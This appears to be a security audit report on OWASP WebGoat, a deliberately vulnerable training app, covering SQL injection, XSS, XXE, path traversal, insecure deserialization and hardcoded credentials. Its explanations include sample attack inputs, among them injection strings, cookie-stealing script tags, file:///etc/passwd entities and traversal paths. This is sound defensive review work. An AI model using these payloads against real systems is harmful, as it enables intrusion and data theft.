### [MEDIUM] Hardcoded password salt (crypto misuse)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: These password salts are hardcoded and shared, making them predictable and static across all users. If these salts are used for password hashing, an attacker who obtains the password database can precompute a dictionary for the known salt and crack all passwords offline; identical passwords will also produce identical hashes. Use a unique, randomly generated salt per user with a strong password hashing algorithm such as bcrypt, scrypt, or Argon2.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [CRITICAL] Missing authorization on user creation allows arbitrary admin account creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `POST` handler performs no authorization check, unlike the `usersFixed` endpoint. An attacker can submit a JSON `User` object with `"admin": true` to either path, including the supposedly fixed `access-control/users-admin-fix` path, and the repository will persist it. This allows any user to create an administrator account and gain full privileged access.

### [HIGH] Missing authorization on user listing exposes all user data and password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: This endpoint returns all users to any caller without verifying that the caller is an administrator. The `DisplayUser` objects are constructed using `PASSWORD_SALT_SIMPLE`, exposing password-derived data for every account. An attacker can enumerate all users and potentially crack password hashes. The HTML `listUsers` endpoint at lines 33-48 has the same missing authorization flaw.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect (unvalidated redirect)
- **File**: `src/main/java/org/owebgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is taken directly and used to construct a `redirect:` ModelAndView without any validation or allow-list. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example/` and the application will issue a 302 redirect to an external attacker-controlled site. This enables phishing, credential theft, and bypassing URL-based security controls, since the initial link appears to be on the trusted WebGoat domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in Profile Picture Upload Allows Arbitrary File Write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is taken directly from user input and used to construct the destination file without sanitization. An attacker can supply a value such as `../../../../tmp/evil.jsp` or an absolute path, causing `new File(uploadDirectory, fullName)` to resolve outside the intended upload directory. The file is created and its contents written before `attemptWasMade()` compares canonical paths, so the traversal is not prevented by that later check. This allows an authenticated attacker to write arbitrary files to any location writable by the application process, potentially overwriting application files, configuration, or deploying executable content, which can lead to remote code execution.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path Traversal via Incomplete Sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The fix removes only the exact substring `"../"` from `fullName`. An attacker can bypass this by submitting a value such as `....//` because the inner `../` is removed, leaving a new `../` sequence. On Windows, `..\` is also not sanitized. If `super.execute()` uses `fullName` to construct the destination file path, this allows writing files outside the intended upload directory, potentially overwriting application files or configuration and leading to arbitrary code execution.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal allows reading arbitrary `.jpg` files via URL-encoded traversal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The endpoint only checks the raw query string for `..` and `/`, but `request.getParameter("id")` returns the URL-decoded value. An attacker can bypass the filter by percent-encoding the traversal sequence, e.g. `?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`. This decodes to `../../path-traversal-secret`, and `new File(catPicturesDirectory, "../../path-traversal-secret.jpg")` resolves outside the intended `cats` directory. The subsequent check `catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")` then returns the secret file contents to the attacker. More generally, any existing `.jpg` file on the server filesystem can be retrieved if the attacker can guess its path.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip path traversal allows arbitrary file write during ZIP extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name is used directly to construct the destination file without validating that the resolved path stays inside `tmpZipDirectory`. An attacker can upload a ZIP archive containing entries such as `../../../../tmp/evil.sh` or an absolute path like `/tmp/evil.sh`. During extraction, `Files.copy` writes the entry content to the resolved path, enabling arbitrary file creation or overwriting outside the intended temporary directory. If the web application process has sufficient permissions, this can lead to overwriting application files, dropping a web shell, or achieving remote code execution. The `REPLACE_EXISTING` option makes overwriting existing files trivial.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-565
- **Evidence**:
```
String cookieUsername;
try {
  cookieUsername = EncDec.decode(cookieValue).toLowerCase();
} catch (Exception e) {
  return failed(this).output(e.getMessage()).build();
}
if (users.containsKey(cookieUsername)) {
  if (cookieUsername.equals(ATTACK_USERNAME)) {
    return success(this).build();
  }
}
```
- **Explanation**: The `spoof_auth` cookie is created with `EncDec.encode(lowerCasedUsername)` and later trusted solely on the basis of `EncDec.decode(cookieValue)`. There is no HMAC, signature, or server-side session state binding the cookie to an authenticated user. An attacker can compute `EncDec.encode("tom")` and send it as the `spoof_auth` cookie to `/SpoofCookie/login`; the endpoint will return `success` without requiring `tom`'s password. This is a complete authentication bypass for the target user.

### [MEDIUM] Hardcoded credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid plaintext credentials for all application users are embedded in the source code. Anyone with access to the source code or a decompiled JAR can learn these passwords and authenticate as `webgoat`, `admin`, or `tom`. Hardcoded credentials must not be used in a real application.

### [LOW] Authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is used for an authentication decision but is not marked `HttpOnly`. As a result, it can be read by JavaScript if any XSS flaw exists in the application, allowing the cookie to be stolen. The cookie should be created with `setHttpOnly(true)` to reduce the impact of XSS.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible cookie encoding allows forgery and authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-565
- **Evidence**:
```java
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
public static String encode(final String value) {
  if (value == null) {
    return null;
  }

  String encoded = value.toLowerCase() + SALT;
  encoded = revert(encoded);
  encoded = hexEncode(encoded);
  return base64Encode(encoded);
}
```
- **Explanation**: The cookie value is protected only by a deterministic, reversible obfuscation (Base64, hex, string reversal) and a static salt. There is no cryptographic MAC, signature, or keyed hash. An attacker who observes one valid encoded cookie can decode it, recover the static `SALT`, and then encode arbitrary values (e.g., a different username or role) to forge a valid cookie. If this encoding is used for authentication or authorization cookies, it enables cookie spoofing, session forgery, and privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection in `userid_6a` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is passed directly into `injectableQuery()` and concatenated into a SQL query without parameterization or escaping. An attacker can send a crafted value such as `' OR '1'='1` or `' UNION SELECT ... --` to alter the query structure. Because the code uses `Statement.executeQuery()` and renders the resulting table contents back to the user, this allows an unauthenticated attacker (or any user able to reach the lesson endpoint) to read arbitrary tables, bypass authentication logic, and potentially extract sensitive data such as passwords from the `user_system_data` table. The `unionQueryChecker` regex does not prevent injection; it only influences the success message and can be bypassed with comments or other SQL syntax.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query. An attacker can submit a crafted value such as `' OR '1'='1' --` to alter the query logic, or use stacked queries / destructive statements if supported by the database. This allows unauthorized reading of `access_log` data, bypassing of intended query constraints, and potentially modification or deletion of database content.

### [MEDIUM] Reflected XSS via unsanitized SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: When the injected `action_string` causes a SQL syntax error, the database exception message often includes the full query containing the attacker-controlled input. That message is concatenated into an HTML string without encoding or sanitization. An attacker can submit input such as `'><script>alert(document.cookie)</script>` to trigger a SQL error and have the script rendered in the victim's browser when the lesson output is displayed, leading to script execution in the application context.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection in `userid` parameter despite PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
try (Connection connection = dataSource.getConnection()) {
  PreparedStatement query =
      connection.prepareStatement(
          queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
  ...
  query.setInt(1, count);
  ...
  ResultSet results = query.executeQuery();
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL query string. Although `PreparedStatement` is used, only `login_count` is bound as a parameter; `accountName` is not. An attacker can supply a value such as `' OR '1'='1' --` or `' UNION SELECT ... --` to alter the query and retrieve all rows from `user_data` or other tables. This leads to unauthorized data disclosure and potential further database compromise depending on the database user's privileges.

### [MEDIUM] Reflected Cross-Site Scripting via unescaped user input in output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:55`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The `login_count` parameter is reflected in the HTML `output` without encoding or sanitization. The `queryString` also contains the unescaped `accountName` value, which is reflected in the same output on success/error paths. WebGoat renders `AttackResult.output` as HTML, so an attacker can submit values such as `<script>alert(document.cookie)</script>` in `login_count` or `userid` and have the script execute in a victim's browser when the response is rendered. This is a classic reflected XSS vulnerability.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee search query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed with `Statement.executeQuery()`. An attacker can supply values such as `name=' OR '1'='1` or use UNION-based injection to bypass the `auth_tan` check, extract arbitrary data, and potentially modify data depending on database permissions. This is a classic SQL injection with full query control.

### [MEDIUM] Reflected XSS in generated HTML table
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: `generateTable` writes database values into an HTML table without any HTML encoding. Because the preceding query is SQL injectable, an attacker can use a UNION-based payload to return `<script>alert(document.domain)</script>` as a column value. The resulting `output` is returned to the browser and rendered by the WebGoat frontend, leading to script execution in the victim's session. Even without SQL injection, any attacker-controlled data in the database would be rendered unsafely.

### [MEDIUM] Reflected XSS through unescaped SQL exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88-90,94-96`
- **CWE**: CWE-79
- **Evidence**:
```
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: `e.getMessage()` is concatenated into the HTML output without encoding. Database exception messages typically include the failing SQL statement, which contains the user-controlled `name` and `auth_tan` values. By submitting a value that causes a syntax error and includes HTML/JavaScript, an attacker can achieve reflected XSS when the frontend renders the `output` field. This also leaks internal SQL/database details.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement without parameterization or escaping. An attacker can inject arbitrary SQL through either parameter, e.g. by submitting `name=' OR '1'='1` or by appending additional statements such as `'; UPDATE employees SET salary=...;--`. Because the statement is executed with an updatable result set inside a transaction, the attacker can read, modify, or delete employee data, and the lesson logic will even commit injected changes when the salary conditions are satisfied. This is a fully exploitable SQL injection vulnerability.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization (XStream RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
} catch (Exception ex) {
  return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
}
```
- **Explanation**: The `payload` request parameter is taken directly from the user and passed to `XStream.fromXML()`. XStream is a Java XML deserialization library with a long history of critical deserialization vulnerabilities (e.g., CVE-2013-7285, CVE-2020-26217, CVE-2021-21344) that allow remote code execution by crafting malicious XML using gadget chains such as `ProcessBuilder`, `DynamicProxy`, or `EventHandler`. The attempted input sanitization only removes a few characters and does not mitigate these attacks. An attacker can send a crafted XML payload to `/VulnerableComponents/attack1` and execute arbitrary system commands on the WebGoat server, achieving full remote code execution.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS) in cart output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string without any encoding or sanitization. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=x` and, if a victim opens it, the script executes in the victim's browser in the context of the WebGoat origin. This can lead to session hijacking, account takeover, or further client-side attacks. The `XSS_PATTERN` check is only used for lesson completion logic and does not prevent the reflected payload from being rendered.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
try {
  Comment comment = comments.parseXml(commentStr, false);
  if (fileContentsForUser.contains(comment.getText())) {
    comment.setText("Nice try, you need to send the file to WebWolf");
  }
  comments.addComment(comment, user, false);
} catch (Exception e) {
  return failed(this).output(e.toString()).build();
}
```
- **Explanation**: The endpoint accepts arbitrary user-controlled input and passes it to `comments.parseXml(commentStr, false)`. The `false` argument indicates that the XML parser is invoked in an insecure mode, allowing external entity resolution. An authenticated attacker can submit an XML payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment>&xxe;</comment>`. The parser will resolve the external entity, enabling arbitrary file disclosure, SSRF against internal services, or denial-of-service via entity expansion. Additionally, the exception handler returns `e.toString()` to the client, which can leak parser error messages containing sensitive data during error-based XXE exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XXE due to conditionally disabled XML external entity restrictions
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:73-77`
- **CWE**: CWE-611
- **Evidence**:
```
      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }
```
- **Explanation**: When `parseXml` is called with `securityEnabled == false`, the `XMLInputFactory` is left with default settings, allowing external DTDs and external entities. An attacker who controls the XML passed to this method can submit a payload such as `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and reference `&xxe;` in a comment field. JAXB will resolve the entity, returning file contents in the parsed `Comment` and exposing local files or enabling SSRF. The protection must be unconditional (or DTDs disabled entirely), not dependent on a caller-supplied flag that is currently disabled.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML and passes `false` to `comments.parseXml()`, which in this lesson selects the insecure XML parser configuration that does not disable DTDs or external entities. An attacker can submit a request with `Content-Type: application/xml` and a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` to have the parser resolve the external entity. This enables local file disclosure, internal network probing/SSRF, and denial-of-service via entity expansion. The parsed comment is then used by `checkSolution()`, and parser errors are returned to the user, making the XXE exploitable from the endpoint.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML via `@RequestBody String commentStr` and passes it to `comments.parseXml(commentStr, false)`. In this lesson’s parser configuration, external entities are resolved. An attacker can submit a crafted XML document containing a `DOCTYPE` with an external entity, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, and reference it inside the comment text. This allows arbitrary local file disclosure and SSRF to internal services, and can also be abused for denial-of-service via entity expansion.

### [LOW] Information Disclosure via Stack Trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception triggered by the attacker (e.g., malformed XML, parser errors, failed entity resolution) is returned to the client as a full Java stack trace. This exposes internal class names, source file paths, and library/version details, aiding reconnaissance for further attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in file upload allows arbitrary file write/delete
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: The uploaded filename (`multipartFile.getOriginalFilename()`) is fully attacker-controlled and is passed directly to `Path.resolve()` without any validation or sanitization. If the filename is an absolute path (e.g. `/tmp/pwned`) or contains `../` sequences (e.g. `../../../../etc/cron.d/backdoor`), `resolve()` will escape the intended per-user directory. `Files.deleteIfExists()` then deletes the target file, and `Files.copy()` writes the uploaded content to that arbitrary location. An authenticated low-privileged attacker can overwrite or delete arbitrary files writable by the application process, potentially achieving remote code execution by writing a webshell into a served directory or by overwriting application configuration/keys. The same unsanitized pattern is also used for `username` when constructing `destinationDir` at line 86, providing an additional traversal vector if usernames are not strictly validated.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Stored XSS via user-uploaded files served inline
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-79
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: WebWolf stores user-supplied files under `fileLocation`, and this configuration exposes them directly through `/files/**`. Spring’s resource handler serves these files using a content type derived from the file extension. An attacker can upload an HTML or SVG file containing JavaScript and trick another user into visiting `/files/<uploaded-file>`. The browser executes the script in the WebWolf origin, enabling session hijacking, CSRF, or other malicious actions. The handler should force `Content-Disposition: attachment` and/or restrict served content types to safe, non-executable formats.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator endpoints expose sensitive environment and configuration data
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health, configprops
```
- **Explanation**: The Spring Boot Actuator `env`, `configprops`, and `health` endpoints are exposed over HTTP. If these endpoints are not protected by Spring Security, an unauthenticated attacker can request `/WebGoat/actuator/env` and `/WebGoat/actuator/configprops` to read environment variables, application properties, datasource URLs, internal file paths, and other configuration details. `show-details=always` additionally exposes detailed health information. This information disclosure can be used to fingerprint the application and aid further attacks.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Error responses will always include full Java stack traces. An attacker can intentionally trigger errors to obtain internal class names, file paths, library versions, and potentially SQL or framework internals. This information disclosure helps an attacker refine further exploitation attempts.

### [LOW] Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set, the TLS keystore password defaults to the well-known value `password`. An attacker who obtains the packaged keystore can decrypt it with this default password and extract the private key, undermining the TLS protection. The default should be removed or replaced with a strong randomly generated secret.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in JavaScript source that is served to the browser. Any user can view the page source or developer tools and extract valid credentials for the user `Jerry`, then authenticate to `JWT/refresh/login` and obtain tokens. This allows impersonation and bypasses authentication.

### [MEDIUM] JWT stored in localStorage accessible to XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
...
headers_to_set['Authorization'] = 'Bearer ' + localStorage.getItem('access_token');
```
- **Explanation**: Access and refresh tokens are stored in `localStorage`, which is readable by any JavaScript running in the same origin. If an attacker can execute script via XSS or another client-side vulnerability, they can steal these tokens and take over the authenticated session. Tokens should be kept in memory or protected `httpOnly` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [MEDIUM] DOM-based Cross-Site Scripting via unsanitized HTML in feedback/output rendering
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-180`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The server-supplied `feedback` and `output` values are inserted into the DOM using `$.fn.html()`. `polyglot.t()` is a translation helper and does not HTML-encode its input, so any HTML or JavaScript contained in the server response is rendered and executed in the WebGoat origin. WebGoat attack forms commonly reflect user-controlled input in `data.feedback` or `data.output`, so a malicious payload submitted through a lesson can lead to DOM XSS. `onErrorResponse` also calls `renderFeedback(data.responseText)` for HTTP 403 responses, which is another sink for the same issue. The `removeSlashesFromJSON` helper only strips backslashes and provides no XSS protection. The fix is to insert these values with `.text()` or sanitize them before assigning to `.html()`.
